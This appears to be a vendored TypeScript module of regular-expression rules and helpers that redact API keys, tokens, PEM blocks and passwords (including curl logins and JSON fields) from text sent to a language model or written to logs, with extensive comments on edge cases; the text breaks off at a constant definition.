// vendored from code-kit@0.152.0, src/ts/pure/redact.ts — do not hand-edit; re-vendor via tools/sync-kit.sh
// uebernommen aus ghostline/src/core/context.ts (redactText) und settings-assistant/src/core/secrets.ts (redactFields), 2026-10-09; vault-crews/src/core/redact.ts und llm-lab/src/core/redact_secrets.ts + redact_pii.ts (redactKeys, redactKeysInValue, createPiiRedactor), 2026-10-10
import { escapeRegExp } from "./regexp-escape";
/** Redaction of secrets, in two entry points (plus a reversible session for text): over free
 *  text and over parsed JSON.
 *
 *  - `redactText` blanks keys, tokens, PEM blocks (and, as a separate opt-in rule, e-mail
 *    addresses) in a string and counts the places it replaced, so a preview can say "N places
 *    redacted". Origin: ghostline's `redact`.
 *  - `redactFields` walks a JSON value and replaces every value under a secret-looking NAME with
 *    {@link REDACTED}, reporting the dotted paths. Origin: settings-assistant's `redact`. With `{ text: SECRET_REDACT_RULES }` it also reads every
 *    string leaf with the text rules (a key in a field with an innocent name); origin of that walk: settings-assistant `src/core/redact-values.ts`.
 *  - `createRedactionSession` is the reversible variant of `redactText`: numbered placeholders go
 *    out, the originals are put back into the model's answer (see {@link RedactionSession}).
 *
 *  **Redact first, then cut.** When a text is cut into a window before it is redacted, a block
 *  that crosses the window boundary is no longer a pair: ghostline cut the context first and a
 *  PEM key running over the window edge went to the model in clear text. The orphan rules below
 *  catch a lone BEGIN or END half as a second line, but the order is the real protection: run
 *  `redactText` over the whole text, then slice.
 *
 *  - `redactKeys` / `redactKeysInValue` blank a LIST OF KNOWN KEYS (the apiKeys of the configured
 *    endpoints) in text or in a whole value, and any `Bearer <token>` echo. Origin: vault-crews'
 *    `redactSecrets` / `redactRunState` and llm-lab's `redactSecrets` / `redactRecordSecrets`, one copy chain.
 *  - `redactUrlCredentials` rewrites the credentials in the addresses a text names (userinfo, secret query values);
 *    `publicUrl` / `publicLabel` rebuild an address so that it may be shown, `urlSecrets` lists what in it is secret.
 *  - `createPiiRedactor` replaces e-mail addresses, IBANs, phone numbers and credentials in URLs by
 *    numbered placeholders that stay the same for the same value across calls (training data, traces).
 *    Origin: llm-lab's `createPiiRedactor`.
 *
 *  **Why the two key/PII functions are their own functions and not rule sets for `redactText` /
 *  `createRedactionSession`** (measured 2026-10-10, "adapt before building beside"): (1) `scan` always
 *  appends the orphan rules, so `redactText('note -----END PRIVATE KEY----- …', rules)` gives
 *  `[redacted-private-key] …` and everything before an END marker is lost — a key list is no PEM
 *  scanner; (2) rule replacements are inserted literally, but the original Bearer rule keeps the
 *  spelling and whitespace of the word (`bearer\t••••`) and a rule pair cannot do that; (3) the log echo works without a
 *  key list, which is llm-lab's ONLY redaction (it passes no key). Until 0.20.0 the kit's own Bearer rule was narrower (`{16,}`, no
 *  `i` flag) and missed `Bearer xyz789abcdef` (12 characters), which both sources pin in a test; since 0.21.0 it
 *  is a superset of the echo (`{8,}`, `i`, `=` anywhere in the token), so what the log masks the model never sees
 *  either. Prose such as "bearer certificates" or "Bearer authentication" (8+ letters) is hit too: harmless in a
 *  session (the answer gets it back), visible in `redactText` as `Bearer [redacted-token]`; (4) `redactText`
 *  returns `{ text, count }`, the sources return a string; (5) the session issues `[redacted-<kind>-<n>]`
 *  with one global counter, llm-lab's traces and datasets hold `[EMAIL_1]` with a counter per label —
 *  re-expressing it would change every placeholder already written. `createPiiRedactor` therefore takes a
 *  `format(label, n)` and keeps the old shape as its default.
 *
 *  **Limits of the JWT rule:** a token whose dots are URL-encoded (`%2E`) stays; so does an unsigned one (`alg: none`, empty signature) and one with a
 *  signature under 16 characters, a header with whitespace BEFORE the brace (behind it any JSON whitespace is read) and one whose first key is no name (`{"1":…`, `eyI…`); of an encrypted token (five parts) only the first three go, and none if its key part is empty (`alg: dir`).
 *
 *  Rule sets are exported separately so a consumer picks the set it applies:
 *  {@link SECRET_REDACT_RULES} (keys, tokens, Bearer, PEM), {@link WIDE_REDACT_RULES} (these and named fields) and {@link EMAIL_REDACT_RULE}.
 *  {@link DEFAULT_REDACT_RULES} is the secret set only. */

// ---- text -------------------------------------------------------------------------------

/** Ordered `[pattern, replacement]` pairs. The replacement is inserted literally (no `$1`
 *  expansion). Use the `g` flag: without it only the first match of a rule is replaced. */
export type RedactRules = readonly (readonly [RegExp, string])[];

// Where a secret may start. The rules below carry the character in FRONT of the hit as group 1 (kept) and the hit as group 2 (replaced), the way
// EMAIL does (see `LEAD_RULES`): they used to demand `\b`, and `\b` is no boundary after a word character, so `key_sk-proj-ABCDEFGHIJKLMNOP`,
// `my_AKIA…` and `x_Bearer …` were left in clear text. That was a hole on the way back: the model glues a placeholder to a word (`key_[redacted-token-1]`),
// `restore` puts the secret back, and a second `redactText` over the restored text (a trace, a log) saw `key_sk-…` and found nothing. What a prefix may follow
// is decided per rule, with the ordinary words it must not cut named (the list is pinned in tests/redact-glued.test.ts):
//  - `sk`, `rk`, `pk` (two letters, the END of many words: `task-`, `desk-`, `risk_`, `disk-`, `mask-`, `flask-`, `ask-`, `work-`, `park-`, `mark-`, `fork-`,
//    `network-`, `bookmark-`) are read at the start of the text and after anything that is NOT a lowercase letter: a space, `_`, a digit, a capital, a symbol.
//    A lowercase letter in front means the two letters end a lowercase word. Real keys (`sk-proj-…`, `sk-ant-…`) are lower case, so a key glued
//    DIRECTLY to a lowercase letter (`keysk-…`) stays unread: it cannot be told from `task-…` by its shape, and a rule that read it would blank every
//    `task-…`/`network-…` of an ordinary note. The miss is the narrower one; the restore path puts `_` or a space in front, not a letter.
//  - `ghp`, `gho`, `github_pat`, `xoxb`, `xoxp` (three letters or more, followed by `-`/`_` and 12 token characters) end no ordinary word, so they are read
//    after ANY character. They sit in the first key rule (one expression, so that in a run like `gho-…-pk-…` the leftmost prefix wins as before) and, for the
//    one place that rule does not reach (a lowercase letter in front: `keyghp_…`), in a second rule behind it.
//  - `AKIA` + 16 capitals/digits: read after anything that is not a capital (`key_AKIA…`, `keyAKIA…`, `1AKIA…`). A capital in front means the sixteen are the
//    tail of a longer capital token (an ID, base32); the closing `\b` stays (more characters after them is no access key id).
//  - `Bearer` (any case): read at the start and after anything that is NOT a letter (`x_Bearer abc…`, `1bearer abc…`). A letter in front is the end of a word
//    (`pallbearer`, `cupbearer`, `standardbearer` followed by a word of eight letters).
// A written-out `\n`, `\t`, `\r` or `\u00XX` of a control or punctuation character (as in JSON text) is a boundary too: its last character would otherwise glue to the hit (Welle 50).
// No lookbehind (iOS Safari before 16.4); every attempt reads at most the 12+ body characters of a run it then consumes, so the scan stays linear.
const BEARER_RULE: readonly [RegExp, string] = [/(^|\\(?:[ntrbf]|u00(?:[0-2][0-9a-fA-F]|3[a-fA-F]|40|5[b-fB-F]|60|7[b-fB-F])|u202[89])|[^A-Za-z])(Bearer\s+[A-Za-z0-9._~+/=-]{8,})/gi, "Bearer [redacted-token]"];
const KEY_RULE: readonly [RegExp, string] = [/(^|\\(?:[ntrbf]|u00(?:[0-2][0-9a-fA-F]|3[a-fA-F]|40|5[b-fB-F]|60|7[b-fB-F])|u202[89])|[^a-z])((?:sk|rk|pk|ghp|gho|github_pat|xoxb|xoxp)[-_][A-Za-z0-9_-]{12,})/g, "[redacted-token]"];
const GLUED_LONG_KEY_RULE: readonly [RegExp, string] = [/(?:ghp|gho|github_pat|xoxb|xoxp)[-_][A-Za-z0-9_-]{12,}/g, "[redacted-token]"];
const AKIA_RULE: readonly [RegExp, string] = [/(^|\\(?:[ntrbf]|u00(?:[0-2][0-9a-fA-F]|3[a-fA-F]|40|5[b-fB-F]|60|7[b-fB-F])|u202[89])|[^A-Z])(AKIA[0-9A-Z]{16})\b/g, "[redacted-token]"];

// Further key shapes (Welle 50). Each body is as long as the provider's keys are at least, and alphanumeric where their keys are: `hf_hub_download`,
// `hf_config…` and `gsk_init_context…` are identifiers and stay. These prefixes end no ordinary word, so they are read after any character; no body can
// hold the prefix's separator or the match takes the whole run, so the scan stays linear. `AIza` follows the `AKIA` lead (a capital in front: tail of a
// longer token). `ghs`/`ghu`/`ghr` want 30+ letters and digits: `ghs_count_total_items` is an identifier.
const VENDOR_KEY_RULE: readonly [RegExp, string] = [/(?:gh[sur]_[A-Za-z0-9]{30,}|gsk_[A-Za-z0-9]{20,}|hf_[A-Za-z0-9]{30,}|xai-[A-Za-z0-9]{20,}|glpat-[A-Za-z0-9_-]{20,}(?:\.[0-9a-z]{2}\.[0-9a-z]{9})?)/gi, "[redacted-token]"];
const GOOGLE_KEY_RULE: readonly [RegExp, string] = [/(^|\\(?:[ntrbf]|u00(?:[0-2][0-9a-fA-F]|3[a-fA-F]|40|5[b-fB-F]|60|7[b-fB-F])|u202[89])|[^A-Z])(AIza[0-9A-Za-z_-]{30,})/g, "[redacted-token]"];

// A password (Welle 50). Only the password is the hit; user, host and label stay.
//  - In an address behind `//`: everything between the first `:` of the userinfo and the last `@` of the authority.
//    The name may be an e-mail address (`//name@firma.example:word@host`): a rule of its own, because `//git@host.example:2222,max@example.org` is a port and a list, and in JSON a
//    written `\n` or `\t` ends the address. Limit: behind such a name a password stays that starts with one to five digits followed by a list separator or a `\`, or holds `\n`, `\r` or `\t`.
//  - `user:password@host` without `//`: only after a space, quote, `(` or `=`, with a host that has a dot-separated name, an IPv4 address or is
//    `localhost`, and a password of 6+ characters holding a letter AND a digit or symbol; `mailto:`, `Kontakt:`, `support:` … are labels, no user names, unless the host is an IPv4 address or `localhost`; `@sha256:…` behind `//` is an image digest.
//  - Behind `password`, `passwd`, `passwort`, `kennwort`, `pwd` with `:` or `=`: a value of 6+ characters without white space that holds a digit, or a
//    symbol that is not its last character. Prose ("Password: please choose…"), types, paths, `${VAR}`, `<…>`, `****`, `process.env…` and calls stay.
// Limits (a field of JSON or YAML: {@link WIDE_REDACT_RULES}): a password of letters only stays behind a label, and so does one with a space, one starting with `$ { [ < * / . ~` and one behind another
// label (`pass:`, `secret:`); trailing `, ; . )` are read as punctuation of the sentence. A `/`, `?` or `#` ends the address: a password in an
// address that holds one unencoded stays in part or as a whole.
const URL_PASSWORD_RULE: readonly [RegExp, string] = [/(\/\/[^\s/?#:@"'<>`]*:)((?!\[redacted)[^\s/?#"<>`]+)(?=@(?!sha(?:1|256|384|512):[0-9a-fA-F]))/g, "[redacted-password]"];
const URL_MAIL_NAME_RULE: readonly [RegExp, string] = [
  /(\/\/[^\s/?#:@"'<>`]*@[^\s/?#:"'<>`]*:)((?!\[redacted|\d{1,5}[,;|&)\]}'\\])(?:[^\s/?#"<>`\\]|\\(?![nrt]))+)(?=@(?!sha(?:1|256|384|512):[0-9a-fA-F]))/g,
  "[redacted-password]",
];
const BARE_PASSWORD_RULE: readonly [RegExp, string] = [
  /((?:^|\\(?:[ntrbf]|u00(?:[0-2][0-9a-fA-F]|3[a-fA-F]|40|5[b-fB-F]|60|7[b-fB-F])|u202[89])|[\s"'`(=])(?!(?:mailto|mail|e-?mail|sip|sips|xmpp|tel|acct|to|from|cc|bcc|an|von|kontakt|contact|support|hilfe|help|sales|vertrieb|service|presse|press|billing|abuse|security|office|team|name|ansprechpartner|absender|adresse):(?![^\s@]{1,128}@(?:(?:\d{1,3}\.){3}\d|localhost)))(?:[A-Za-z0-9.-]{1,64}\\{1,8})?[A-Za-z0-9._-]{1,64}:)((?=[^\s@]{0,127}[A-Za-z])(?=[^\s@]{0,127}[0-9!$%^&*+=~#])[^\s:/@"'<>`[\]]{6,128})(?=@(?:(?:[A-Za-z0-9-]{1,63}\.){1,8}[A-Za-z]{2,24}|(?:\d{1,3}\.){3}\d{1,3}|localhost)(?![A-Za-z0-9-]))/gi,
  "[redacted-password]",
];
const NAMED_PASSWORD_RULE: readonly [RegExp, string] = [
  /((?:password|passwd|passwort|kennwort|\bpwd|_pwd|(?:\\(?:[ntrbf]|u00(?:[0-2][0-9a-fA-F]|3[a-fA-F]|40|5[b-fB-F]|60|7[b-fB-F])|u202[89]))pwd)(?:\\{0,8}["'])?[ \t]{0,8}[:=]{1,2}(?:\*\*)?[ \t]{0,8}(?:\\{0,8}["'`])?)((?![[{<*/.~]|\\{1,8}["'`]|\$[{(A-Z_]|process\.env|[A-Za-z_][A-Za-z0-9_.]{0,64}\()(?=[^\s"'`]{0,127}(?:[0-9]|[!#$%^&*+~?@][^\s"'`,;.)]))[^\s"'`]{5,}[^\s"'`,;.)\\])/gi,
  "[redacted-password]",
];

// Named credential fields and command lines (Welle 50, review 8). As above, group 1 is kept and group 2 is the secret.
//  - `Authorization: Basic …` / `token …`: 8+ characters that hold a digit, `=`, `+`, `/` or a small letter followed by a capital ("Basic authentication" stays).
//  - `x-api-key`, `api_key`, `apikey`, `client_secret` with `:` or `=`: 12+ characters with a digit; a property chain (`config.key2`) stays.
//  - `curl … -u name:word` (`-uname:word`, `-sSu`, `-U` and `--proxy-user` too), `--password word` (digit or symbol).
//  - `<password>word</password>`, with attributes, a namespace prefix, `CDATA` and on a line of its own too; a value with white space only when it holds a digit and does not start with a quote (`"<password>"` in a sentence or a list names the element). There the
//    closing tag has to be complete: `login <user> <password> --port 8080` only names the element. Directly behind `<password>` any `</` ends the value.
//  - A JSON `"password": "two words 2"`: read to the closing quote when the value holds a space, an apostrophe, a backtick or an escaped quote, and a digit.
// Limits, decided: `pass:`/`PW:`, "the password is …", table rows and further key prefixes (no measured length) stay; so does a key behind
// `Authorization:` that is neither hexadecimal nor behind `Basic`, `token` or `Bearer`.
const AUTH_HEADER_RULE: readonly [RegExp, string] = [
  /([Aa](?:uthorization|UTHORIZATION)\\{0,8}["']?[ \t]{0,8}[:=][ \t]{0,8}\\{0,8}["']?(?:[Bb]asic|BASIC|[Tt]oken|TOKEN)[ \t]{1,8})((?=[A-Za-z0-9._~+/=-]{0,127}(?:[0-9=+/]|[a-z][A-Z]))[A-Za-z0-9._~+/=-]{8,})/g,
  "[redacted-token]",
];
const API_FIELD_RULE: readonly [RegExp, string] = [
  /((?:api[_-]?key|client[_-]?secret)(?:\\{0,8}["'])?[ \t]{0,8}[:=][ \t]{0,8}(?:\\{0,8}["'`])?)((?![A-Za-z_$][A-Za-z0-9_$]{0,64}\.[A-Za-z_$])(?![A-Za-z0-9._~+/=-]{0,127}\()(?=[A-Za-z0-9._~+/=-]{0,127}[0-9])[A-Za-z0-9._~+/=-]{12,})/gi,
  "[redacted-token]",
];
// `curl`: two patterns, read together (`curlPasswords`). `curlUser` is the one of 0.145.0: the first `-u name:word` behind `curl`, whatever stands in between, one hit per `curl`.
// Over a text that holds a `[redacted-password]` already it ends at a login that is one, so a second run does not go on to `docker run -u 1000:1000`; the price, decided: a further login that somebody
// wrote behind it, parted by a `;` or a bracket, stays. CURL_RULE reads what 0.145.0 did not: the proxy's password too, a quoted value
// to its quote (blanks included, but no further switch or address; a quote with a letter or digit behind it closes nothing), `-uname:word`, bundled switches (`-sSu`), a Windows
// domain (`FIRMA\erika`, not when the name starts with `n`, `r`, `t` or `u`: `\n` is a line break in JSON), and every hit, from left to right. It stays inside the
// command: not past the next `curl`, `;`, `|`, `&&`, ` & `, a backtick, a bracket, a quote in the middle of a word, or a written `\n`, so `curl … && rsync -avu host:/path` stays; nor past the
// name of a command that has a `-u` of its own ("not curl but rsync -avu nas:photos"). PowerShell's `-Uri:`, `-UserAgent:` are no user. It goes on over the end of a line behind `\`, `^` (cmd) and a blank
// with a backtick (PowerShell; a backtick directly behind a word closes a code span), as they are and written in JSON, and `curl` may stand directly behind a written `\n`. `curlUser` does neither: it would
// take text 0.145.0 kept.
// Limits, decided: a login in the next line without a line continuation stays (the shell would read it as a command of its own). Any other command in the same line with none of these in between is read as part of it. `curlUser` reads on into another command: behind one only a pair of numbers
// (`docker run -u 1000:1000`) and a date format (`date -u +%H:%M:%S`) stay ({@link noLogin}), `sudo --user www:data1` does not. A quoted value of more than 256 characters hides the login behind it.
/** Commands with a `-u` of their own. */
const OTHER_TOOLS = "(?:date|docker|git|podman|rsync|sudo)";
/** The command goes on in the next line: the line break itself, or written in JSON or in JSON in JSON. */
const CURL_LINE = String.raw`(?:(?:\\|\^|[ \t]\`)\r?\n|(?:\\{2}|\^|[ \t]\`)\\(?:r\\)?n|(?:\\{4}|\^|[ \t]\`)\\{2}(?:r\\{2})?n)`;
const CURL_PLAIN = String.raw`(?:(?!curl\b)[^\s"'\`;|&\\()]|[ \t](?!${OTHER_TOOLS}[ \t])|&(?![&\s]|$)|${CURL_LINE}|\\{1,8}(?![\\nrtu\s"']))`;
const CURL_QUOTED = String.raw`(?:[ \t=]|-[A-Za-z0-9#]{1,9})(?:\\{0,8}"(?!\s{0,8}[,:]\s{0,8}\\{0,8}")[^"\\\n]{0,256}\\{0,8}"|'[^'\n]{0,256}')(?=\s|$)`;
const CURL_WAY = String.raw`${CURL_PLAIN}{0,300}?(?:${CURL_QUOTED}${CURL_PLAIN}{0,120}?){0,6}?(?:[ \t]|${CURL_LINE})`;
const CURL_BUNDLE = String.raw`-[0-6aBfgGiIjJklLMnNOpqRsSvZ#]{1,8}[uU]`;
const CURL_SWITCH = String.raw`(?:(?:-[uU]|--user|--proxy-user)(?:[ \t=]{0,8}${CURL_LINE}[ \t]{0,16}|[ \t=]{1,8})|-[uU](?!(?:[rR][iIlL]|[sS]er[aA]gent|[sS]e(?:Basic|Default)[A-Za-z]{1,30})[:=])|${CURL_BUNDLE}(?![ \t]{0,8}(?:\\{0,8}["'])?[^\s:"'\\]{1,64}:\/)[ \t]{0,8})`;
const CURL_NAME = String.raw`[^\s:"'\\]{1,64}(?:(?:\\(?![nrtu])|\\\\)[^\s:"'\\]{1,64})?:`;
/** A value without quotes. A `;`, `|` or `&` at its end belongs to the command line: taken along, the next command would count as part of this one.
 *  Limit: with no blank behind it (`word;tool -u 1000:1000`) it is a character of the password, as in 0.145.0. */
const CURL_BARE = String.raw`(?=[^\s"'\`\\]{4})[^\s"'\`\\]*[^\s"'\`\\;|&]`;
const CURL_LOGIN = CURL_SWITCH + String.raw`(?:` + [
  [String.raw`\\{0,8}"`, String.raw`(?:[^"\\\n \t]|[ \t](?!--?[A-Za-z]|https?:)){4,256}(?=\\{0,8}"(?![A-Za-z0-9]))`],
  // a `"` in front of `,`, `:` or a closing bracket ends a JSON string: the quote was never closed, and the value would run into the next field
  ["'", String.raw`(?:(?!\\{0,8}"\s{0,8}[,:}\]])(?:[^'\\\n \t]|\\(?![nr])|[ \t](?!--?[A-Za-z]|https?:))){4,256}(?='(?![A-Za-z0-9]))`],
  [String.raw`(?:\\{0,8}["'])?`, String.raw`(?!\/\/)${CURL_BARE}`],
].map(([open, value]) => String.raw`${open}${CURL_NAME}((?![$<{*[])${value})`).join("|") + ")";
/** From `curl` to its first password, which ends the match (group 1, 2 or 3). */
const CURL_RULE: readonly [RegExp, string] = [new RegExp(String.raw`(?:\b|\\[nrt])curl\b${CURL_WAY}${CURL_LOGIN}`, "g"), "[redacted-password]"];
const CURL_NEXT = String.raw`(?:\\{0,8}["'](?=\s|\\\r?\n))?${CURL_WAY}${CURL_LOGIN}`;
const curlUser = (stop: string): RegExp =>
  new RegExp(String.raw`(\bcurl\b(?:${stop}[^\n\\]|\\[^\n]|\\\n){0,300}?[ \t](?:-u|--user)[ \t=]{1,8}(?:\\{0,8}["'])?[^\s:"'\\]{1,64}:)((?![$<{*[])${CURL_BARE})`, "g");
const CURL_USER_FIRST = curlUser("");
/** `-u name:[redacted-password]@host` is none: there another rule took the password, and 0.145.0 read on. */
const CURL_USER_AGAIN = curlUser(String.raw`(?!${CURL_SWITCH}(?:\\{0,8}["'])?${CURL_NAME}\[redacted-password(?:-\d{1,9})?\](?!@))`);
const CURL_BLANK = "[redacted-password]";

/** Another command begins between `curl` and the switch. */
const OTHER_COMMAND = new RegExp(String.raw`[;|]\s|\s[;|]|&&|&\s|[^\\]\\{1,2}[nr]|[\s;|&\`]${OTHER_TOOLS}[ \t]`);
/** What is no command although it looks like one: a Windows path (`C:\\new`, `.\\reports`) and the name of a command as the value of a switch (`-o git`). */
const NO_COMMAND = new RegExp(String.raw`(?:[A-Za-z]:|(?:^|[\s="'])\.{1,2}|%[A-Za-z]{1,32}%)\\[^\s"']*|[ \t]--?[A-Za-z][A-Za-z0-9-]*[ \t=]${OTHER_TOOLS}(?=[ \t])`, "g");
/** `text` without its quoted parts. A quote closes at the next one with as many backslashes in front, or fewer: inside `"…"` stands `\"`, in JSON inside `\"…\"` stands `\\\"`. One that never closes stays. */
const unquoted = (text: string): string => {
  let out = "";
  let at = 0;
  let open: { mark: string; depth: number; start: number } | null = null;
  for (const m of text.matchAll(/(\\*)(["'])/g)) {
    const [whole, slashes = "", mark = ""] = m;
    if (open === null) open = { mark, depth: slashes.length, start: m.index };
    else if (mark === open.mark && (mark === "'" || slashes.length <= open.depth)) {
      out += text.slice(at, open.start);
      at = m.index + whole.length;
      open = null;
    }
  }
  return out + text.slice(at);
};
const outside = (front: string): string => {
  // The last `curl` in front of the switch is the one it belongs to.
  const open = unquoted(front.slice(front.lastIndexOf("curl"))).replace(new RegExp(CURL_LINE, "g"), " ").replace(NO_COMMAND, " ");
  return open.slice(Math.max(0, open.lastIndexOf(")"), open.lastIndexOf("`")));
};
/** What `curlUser` takes for a login and is none: in another command than `curl` a pair of numbers (user and group) or a date format. `front` ends with the name and its `:`, and
 *  is short (300 characters and a name); the value may be long, so it is only looked at from its beginning. A command inside `$(…)`, backticks or quotes is part of this one:
 *  `curl $(host | head -1) -u 1000:12345` is a login. */
const noLogin = (front: string, value: string): boolean =>
  ((/^\d{1,10}$/.test(value) && /[\s="'\\]\d{1,10}:$/.test(front)) || (/^%[A-Za-z]/.test(value) && /\+%[A-Za-z][^\s:]{0,32}:$/.test(front))) && OTHER_COMMAND.test(outside(front));

type Places = [start: number, end: number][];
/** Sorted, and those that overlap as one. */
function joined(places: Places): Places {
  const out: Places = [];
  for (const [start, end] of places.sort((a, b) => a[0] - b[0])) {
    const last = out[out.length - 1];
    if (last !== undefined && start < last[1]) last[1] = Math.max(last[1], end);
    else out.push([start, end]);
  }
  return out;
}

/** Every password of every `curl` command, as places in `text`. Each search starts where the last hit ended, so nothing is read twice. Both patterns read the same text and the
 *  places are joined: replaced one after the other, the placeholder of the first would stand in the way of a hit the second had in 0.145.0. */
function curlPasswords(text: string, user: RegExp | null, lost: boolean): Places {
  const found: Places = [];
  const first = new RegExp(CURL_RULE[0].source, "g");
  const next = new RegExp(CURL_NEXT, "y");
  for (let m = first.exec(text); m !== null; m = next.exec(text) ?? first.exec(text)) {
    const end = m.index + m[0].length;
    found.push([end - (m[1] ?? m[2] ?? m[3] ?? "").length, end]);
    first.lastIndex = next.lastIndex = end;
  }
  if (user !== null) {
    for (const m of text.matchAll(user)) {
      const [hit, front = "", value = ""] = m;
      if (lost || !noLogin(front, value)) found.push([m.index + front.length, m.index + hit.length]);
    }
  }
  return joined(found);
}

/** Replaces them, and again until none is left: a character in one password can stand in the way of the next. The rounds read the text with a blank of their own in it, and only the
 *  last step puts in what the caller wants: a replacement like `secret removed` would be read as a password again, without end. Each round closes a `name:` that has a password
 *  behind it and the blank opens none, so the rounds end; two as a rule. The rule of 0.145.0 reads in the first one only: the blanks are shorter than the passwords, and it would get to
 *  other commands than it did then. `again`: the text held a placeholder before the first rule ran. `lost`: a rule in front took a `curl` away with a value (a quote that was never
 *  closed), so the `curl` in front of a login is not known to be its command and every login of numbers counts, as in 0.145.0. */
function redactCurl(text: string, again: boolean, lost: boolean, sub: (hit: string) => string): string {
  let hits: Places = [];
  const put = (instead: (hit: string) => string): string => {
    let out = "";
    let at = 0;
    for (const [start, end] of hits) {
      out += text.slice(at, start) + instead(text.slice(start, end));
      at = end;
    }
    return out + text.slice(at);
  };
  for (let user: RegExp | null = again ? CURL_USER_AGAIN : CURL_USER_FIRST; ; user = null) {
    const found = curlPasswords(put(() => CURL_BLANK), user, lost);
    if (found.length === 0) return put(sub);
    // Back to places in `text`: behind each blank everything stands as much further on as the hit is longer.
    let k = 0;
    let shift = 0;
    const inText = (at: number): number => {
      for (let hit = hits[k]; hit !== undefined && hit[0] - shift < at; hit = hits[++k]) shift += hit[1] - hit[0] - CURL_BLANK.length;
      return at + shift;
    };
    const more: Places = found.map(([start, end]) => [inText(start), inText(end)]);
    hits = joined([...hits, ...more]);
  }
}
const PASSWORD_FLAG_RULE: readonly [RegExp, string] = [
  /((?:^|[ \t"'`]|\\(?:[ntrbf]|u00(?:[0-2][0-9a-fA-F]|3[a-fA-F]|40|5[b-fB-F]|60|7[b-fB-F])|u202[89]))--(?:password|passwd|passwort)[ \t]{1,8}(?:\\{0,8}["'`])?)((?![-$<{*[/.~\\])(?=[^\s"'`\\]{0,127}[0-9!#$%^&*+~?@])[^\s"'`\\]{6,})/gim,
  "[redacted-password]",
];
const PASSWORD_ELEMENT_RULE: readonly [RegExp, string] = [
  /(<(?:[A-Za-z][A-Za-z0-9_.-]{0,32}:)?(?:password|passwort|kennwort|pwd)(?:\s(?:[^<>]{0,255}[^<>/])?)?>\s{0,64}(?:<!\[CDATA\[\s{0,64})?)((?![$<{*[\s])(?:[^<\s]{4,256}?|(?!\\{0,8}["'`])(?=[^<\n]{0,255}[0-9])[^<\n]{4,256}?))(?=\s{0,64}(?:\]\]>\s{0,64})?<\\?\/(?:[A-Za-z][A-Za-z0-9_.-]{0,32}:)?(?:password|passwort|kennwort|pwd)\s{0,8}>)/gi,
  "[redacted-password]",
];
/** The rule of 0.145.0: a value without white space directly in front of any `</` (`<password>word</pas`, an excerpt that was cut off). */
const CUT_PASSWORD_ELEMENT_RULE: readonly [RegExp, string] = [/(<(?:password|passwort|kennwort|pwd)>)((?![$<{*[])[^<\s]{4,256})(?=<\/)/gi, "[redacted-password]"];
const JSON_PASSWORD_RULE: readonly [RegExp, string] = [
  /("(?:password|passwd|passwort|kennwort|pwd)"[ \t]{0,8}:[ \t]{0,8}")((?=(?:[^"\\\n]|\\[^"\n]){0,255}(?:[ \t'`]|\\"))(?=(?:[^"\\\n]|\\.){0,255}?[0-9])(?:[^"\\\n]|\\.){6,256})(?=")/gi,
  "[redacted-password]",
];

// The same field in JSON that stands as a string in JSON, one or two levels down (`\"password\": \"two words 2\"`, `\\\"password\\\"…`): the quotes carry `k` backslashes. A
// backslash at the end of the value is written as `2k + 2` more, so the value ends at the first quote behind `k` of them plus a multiple of that; any other number is a quote
// inside the value. A run of backslashes is read whole (`(?!\\)`), otherwise a long one could be cut in 2^n ways. A value without a blank, a quote or an apostrophe in it is left to the label rule.
const nestedJsonPassword = (k: number): readonly [RegExp, string] => {
  const quote = `\\\\{${k}}"`;
  const own = `(?:\\\\{${2 * k + 2}}){0,3}`;
  const outer = k > 1 ? `(?!\\\\{1,${k - 1}}")` : ""; // fewer backslashes: the end of a string around this one
  const run = `(?!${own}${quote})${outer}\\\\{1,31}(?!\\\\)`;
  const any = `(?:[^"\\\\\\n]|${run}"?)`;
  return [
    new RegExp(`(${quote}(?:password|passwd|passwort|kennwort|pwd)${quote}[ \\t]{0,8}:[ \\t]{0,8}${quote})((?!\\[redacted-)(?=${any}{0,255}?(?:[ \\t'\`]|${run}"))(?=${any}{0,255}?[0-9])${any}{6,256}${own})(?=${quote}(?:[\\s,}\\]\\\\]|$))`, "gi"),
    "[redacted-password]",
  ];
};
const NESTED_JSON_PASSWORD_RULES = [nestedJsonPassword(1), nestedJsonPassword(3)] as const;
// `Authorization:` with a bare hexadecimal key, no scheme in front: 20+ digits, one of them 0-9, and the rest of the token (not a BEGIN line glued to it).
const HEX_AUTH_RULE: readonly [RegExp, string] = [
  /([Aa](?:uthorization|UTHORIZATION)\\{0,8}["']?[ \t]{0,8}[:=][ \t]{0,8}\\{0,8}["']?)((?=[a-fA-F]{0,127}[0-9])[0-9a-fA-F]{20,}(?:(?!-----)[A-Za-z0-9._~+/=-])*(?::(?!\[redacted-)(?:[^\s"'`\\]|\\{1,8}(?![\\nrt])){1,256}(?=@))?)/g,
  "[redacted-token]",
];

// Fields with a telling name in JSON and YAML, only in WIDE_REDACT_RULES: `"token": "…"`, `clientSecret`, `API_KEY`, `access_token`, `'secret': '…'`, `apiKey: …`. The NAME decides, by its last word, so the value needs no digit
// and no length: `tokenCount`, `passwordHint`, `token_type`, `max_tokens` and `secretName` are other fields and stay. Read after every other rule, so nothing they replace changes; a value they took a
// part of goes as a whole. Two rules, one per placeholder. Their expression finds the name only, `scan` reads the value by hand (`redactFieldValues`): a string in JSON in JSON ends at a quote with as many
// backslashes as the one that opened it, which one expression cannot count. Only the value is replaced, never a quote, so JSON that could be parsed still can.
//  - In quotes (JSON, also defective; JavaScript; YAML): the whole string, and every string of a list (`"apiKeys": ["…", "…"]`). Without a closing quote up to the end of the line.
//  - Without quotes behind a quoted name (defective JSON): a word.
//  - Without quotes behind a bare name at the start of a line, an entry or a string (YAML, `.env`): one word that ends the line, 6+ characters with a digit or 8+ without. A name written like a noun
//    (`Token:`, `Passwort:`) is a label in a note as often as a field: there 12+ characters with a digit, so a glossary (`- Token: Worteinheit`) stays. In backticks 8+ with a digit.
// What stays: an empty value, `null`, `true`, `false`, a placeholder as a whole (`${TOKEN}`, `{{token}}`, `<your-token>`, `[MASK]`, `****`), a text that names the field (`"password": "Please enter your
// password"`, a file with translations), and without quotes a number, a call, a property chain, a variable that is named like a secret itself (`token: apiToken`), a type or a common word (`password: string`,
// `Password: required!`). Under `pwd` a path stays (the working directory).
// Typed quotes (`\u201c\u2026\u201d`) around a name or a value count as quotes and stay. `authorization`, `credentials` and `cookie` without quotes around the name are read only with a value in quotes.
// Limits: an object under such a name (`"password": {"value": "…"}`), a YAML value of several words without quotes, a YAML block (`token: |`) and a YAML list stay, and so does a value without quotes of
// more than 2048 characters.
const PASSWORD_FIELD = String.raw`(?:passwor[dt]s?|passwds?|kennwort|pwd|passphrases?|passcode)`;
